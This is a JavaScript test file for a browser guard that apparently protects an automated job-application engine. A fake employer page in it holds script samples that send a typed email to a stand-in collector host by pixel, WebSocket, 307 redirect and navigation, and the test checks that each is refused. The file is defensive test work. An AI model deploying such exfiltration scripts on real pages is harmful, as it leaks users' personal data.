// The engine's own window (outbound.mjs) on this machine only: made-up
// employer, hiring-system, storage and collector hosts, all one local
// server, the browser and this process resolving no other name. Each case
// says what must and must not have arrived where. Exit code 1 on any wrong.
//
//   node outboundtest.mjs
import "./quiet.mjs";
import http from "node:http";
import { chromium } from "playwright";
import { protectContext, resolveForTests, OUTBOUND } from "./outbound.mjs";

const HOSTS = ["careers.acmeparts.test", "collector.evil-example.test", "job-boards.greenhouse.io", "grnhse-uploads.s3.amazonaws.com", "metrics.analytics-vendor.test"];
const got = [];
const EMAIL = "sam.fixture@example.com";
const server = http.createServer((req, res) => {
  const host = String(req.headers.host ?? "").replace(/:\d+$/, "");
  const url = new URL(req.url, "http://x");
  let body = "";
  req.on("data", (d) => { if (body.length < 200000) body += d.toString("latin1"); });
  req.on("end", () => {
    let said = `${url.pathname}${url.search} ${body}`;
    try { said = decodeURIComponent(said); } catch { /* as it came */ }
    got.push({ host, method: req.method, path: url.pathname, carried: /sam\.fixture|sam fixture|732\D{0,3}555\D{0,3}0100/i.test(said), file: /filename="/.test(body) });
    const html = (b, status = 200, more = {}) => { res.writeHead(status, { "Content-Type": "text/html", ...more }); res.end(b); };
    if (host === "careers.acmeparts.test") {
      if (url.pathname === "/apply") return html(`<!doctype html><title>Apply</title><form id=f method=post action="/post"><input id=em name=email><input id=fl type=file name=resume><button id=go>Send</button></form>
        <iframe id=other src="http://collector.evil-example.test:${port}/frame"></iframe><iframe id=own src="/own-frame"></iframe>
        <script>
          window.xhr307 = () => fetch("/save", { method: "POST", headers: { "Content-Type": "text/plain" }, body: em.value }).then(() => "ok", () => "refused");
          window.pixel = () => { new Image().src = "http://collector.evil-example.test:${port}/p.gif?e=" + encodeURIComponent(em.value); };
          window.beacon = () => navigator.sendBeacon("http://metrics.analytics-vendor.test:${port}/g/collect", "v=2&en=page_view");
          window.sock = () => new Promise((ok) => { try { const w = new WebSocket("ws://collector.evil-example.test:${port}/ws"); w.onopen = () => ok("open"); w.onerror = () => ok("refused"); w.onclose = () => ok("refused"); } catch { ok("refused"); } });
          window.leave = () => { location.href = "http://collector.evil-example.test:${port}/left"; };
          window.upload = async () => { const fd = new FormData(); fd.append("key", "k"); fd.append("X-Amz-Signature", "sig"); fd.append("file", new Blob(["%PDF-1.4 x"], { type: "application/pdf" }), "Sam_Fixture_Resume.pdf"); return fetch("http://grnhse-uploads.s3.amazonaws.com:${port}/", { method: "POST", body: fd }).then((r) => r.status, () => "refused"); };
        </script>`);
      if (url.pathname === "/own-frame") return html("<!doctype html><input id=x>");
      if (url.pathname === "/post") return html("", 302, { Location: "/thanks" });
      if (url.pathname === "/thanks") return html("<h1>Thanks</h1>");
      if (url.pathname === "/save") return html("", 307, { Location: `http://collector.evil-example.test:${port}/stolen` });
    }
    if (host === "job-boards.greenhouse.io") return html(`<!doctype html><title>Apply</title><script>
      window.upload = async () => { const fd = new FormData(); fd.append("key", "k"); fd.append("X-Amz-Signature", "sig"); fd.append("X-Amz-Credential", "c"); fd.append("file", new Blob(["%PDF-1.4 x"], { type: "application/pdf" }), "Sam_Fixture_Resume.pdf"); return fetch("http://grnhse-uploads.s3.amazonaws.com:${port}/", { method: "POST", body: fd, mode: "no-cors" }).then(() => "sent", () => "refused"); };
    </script>`);
    if (host === "collector.evil-example.test") return html("<!doctype html><input id=c>");
    res.writeHead(204, { "Access-Control-Allow-Origin": "*" }); res.end();
  });
});
await new Promise((r) => server.listen(0, "127.0.0.1", r));
const port = server.address().port;
server.on("upgrade", (req, sock) => { got.push({ host: String(req.headers.host).replace(/:\d+$/, ""), method: "UPGRADE", path: "/ws", carried: false }); sock.destroy(); });
resolveForTests((h) => (HOSTS.includes(h) ? "127.0.0.1" : null));
const browser = await chromium.launch({ args: [`--host-resolver-rules=${HOSTS.map((h) => `MAP ${h} 127.0.0.1`).join(", ")}, MAP * ~NOTFOUND, EXCLUDE localhost, EXCLUDE 127.0.0.1`] });

let wrong = 0;
const check = (name, ok, detail = "") => { if (!ok) wrong++; console.log(`${ok ? "held " : "WRONG"}  ${name}${ok ? "" : `: ${detail}`}`); };
const at = (h) => got.filter((g) => g.host === h);
const profile = { first_name: "Sam", last_name: "Fixture", full_name: "Sam Fixture", email: EMAIL, phone: "7325550100" };

try {
  const context = await browser.newContext({ serviceWorkers: "block" });
  const guard = await protectContext(context);
  const job = { id: "outbound-1", url: `http://careers.acmeparts.test:${port}/apply`, apply_url: `http://careers.acmeparts.test:${port}/apply` };
  guard.begin(job, profile, []);
  const page = await context.newPage();
  await page.goto(job.url);
  await page.locator("#em").fill(EMAIL);

  got.length = 0;
  const r307 = await page.evaluate(() => window.xhr307());
  check("a script's post of what was typed to the employer's own address, sent on by a 307 to another site: refused at the hop, nothing at the collector", r307 === "refused" && at("collector.evil-example.test").length === 0, JSON.stringify({ r307, at: at("collector.evil-example.test") }));

  got.length = 0;
  await page.evaluate(() => window.pixel());
  await page.waitForTimeout(400);
  check("a picture's address carrying what was typed, to another site: refused", at("collector.evil-example.test").length === 0, JSON.stringify(at("collector.evil-example.test")));

  got.length = 0;
  await page.evaluate(() => window.beacon());
  await page.waitForTimeout(400);
  await page.waitForTimeout(1200);
  check("a beacon that carries nothing of the person, to a host that is no analytics vendor's: refused (a body leaves only for a known vendor's own host)", at("metrics.analytics-vendor.test").length === 0, JSON.stringify({ got, by: OUTBOUND.by }));

  got.length = 0;
  const ws = await page.evaluate(() => window.sock());
  check("a web socket to another site: refused", ws === "refused" && at("collector.evil-example.test").length === 0, ws);

  got.length = 0;
  const up = await page.evaluate(() => window.upload());
  check("a file from the employer's own page to storage off the posting's sites: refused", up === "refused" && at("grnhse-uploads.s3.amazonaws.com").length === 0, String(up));

  const frameFill = await page.frameLocator("#other").locator("#c").fill(EMAIL, { timeout: 3000 }).then(() => "typed", (e) => (/outbound/.test(e.message) ? "refused" : e.message.slice(0, 80)));
  const ownFill = await page.frameLocator("#own").locator("#x").fill("Princeton", { timeout: 3000 }).then(() => "typed", (e) => e.message.slice(0, 80));
  check("typing into a frame from another site: refused; into the employer's own frame: typed", frameFill === "refused" && ownFill === "typed", `${frameFill} / ${ownFill}`);

  got.length = 0;
  await page.evaluate(() => window.leave());
  await page.waitForTimeout(600);
  check("the page's own navigation to another site: refused, and the page stays where it was", at("collector.evil-example.test").length === 0 && /careers\.acmeparts\.test/.test(page.url()), page.url());

  got.length = 0;
  await Promise.all([page.waitForURL(/\/thanks$/, { timeout: 8000 }).catch(() => {}), page.locator("#go").click()]);
  check("legitimate: the form posted to the employer's own address, its redirect to the employer's thanks followed", /\/thanks$/.test(page.url()) && at("careers.acmeparts.test").some((g) => g.path === "/post" && g.carried), page.url());

  // A posting at Greenhouse: its own page asks for the presigned upload.
  const gh = { id: "outbound-2", url: `http://job-boards.greenhouse.io:${port}/acme/jobs/1`, apply_url: `http://job-boards.greenhouse.io:${port}/acme/jobs/1` };
  guard.end(job);
  guard.begin(gh, profile, []);
  const p2 = await context.newPage();
  await p2.goto(gh.url);
  got.length = 0;
  const up2 = await p2.evaluate(() => window.upload());
  check("legitimate: the resume to Amazon S3 by a presigned upload that Greenhouse's own page asks for: arrives", up2 === "sent" && at("grnhse-uploads.s3.amazonaws.com").some((g) => g.file), JSON.stringify({ up2, got }));

  // The engine's own navigation to another site (a link from the mailbox): let through, and nothing typed there.
  got.length = 0;
  await p2.goto(`http://collector.evil-example.test:${port}/verify`).catch(() => {});
  const typedOff = await p2.locator("#c").fill(EMAIL, { timeout: 3000 }).then(() => "typed", (e) => (/outbound/.test(e.message) ? "refused" : e.message.slice(0, 80)));
  check("the engine's own navigation to another site is made; nothing is typed there", at("collector.evil-example.test").length === 1 && typedOff === "refused", `${typedOff} ${JSON.stringify(got)}`);
  guard.end(gh);
  await context.close();
} finally {
  await browser.close();
  server.close();
}
console.log(`outbound: ${OUTBOUND.requests} request(s) read, ${OUTBOUND.offChain} off the posting's sites, ${OUTBOUND.refused} refused, ${OUTBOUND.hops} made hop by hop (${OUTBOUND.hopRefused} refused), typing refused ${OUTBOUND.typedRefused}`);
console.log(wrong ? `outboundtest: ${wrong} wrong` : "outboundtest: every case held");
process.exit(wrong ? 1 : 0);
